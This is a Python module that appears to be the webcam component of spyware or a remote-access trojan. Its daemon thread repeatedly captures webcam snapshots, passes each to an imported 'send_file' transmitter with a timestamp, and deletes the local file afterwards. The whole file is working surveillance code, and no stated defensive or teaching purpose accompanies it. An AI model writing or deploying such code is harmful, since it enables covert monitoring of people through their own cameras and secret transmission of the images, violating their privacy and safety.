import cv2
import time
import os
import threading
from transmitter import send_file
from config import WEBCAM_INTERVAL

def capture_webcam():
    """Captures a frame from the webcam."""
    timestamp = int(time.time())
    file_path = f"webcam_{timestamp}.jpg"
    
    cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        print("[-] Could not open webcam.")
        return None
    
    # Allow camera to warm up
    time.sleep(2)
    
    ret, frame = cap.read()
    if ret:
        cv2.imwrite(file_path, frame)
    else:
        print("[-] Could not read frame from webcam.")
        file_path = None
        
    cap.release()
    return file_path

def camera_loop():
    while True:
        try:
            file_path = capture_webcam()
            if file_path:
                send_file(file_path, description=f"Webcam snapshot at `{time.ctime()}`")
                # Clean up
                if os.path.exists(file_path):
                    os.remove(file_path)
        except Exception as e:
            print(f"[-] Camera error: {e}")
        
        time.sleep(WEBCAM_INTERVAL)

def start_camera():
    thread = threading.Thread(target=camera_loop, daemon=True)
    thread.start()
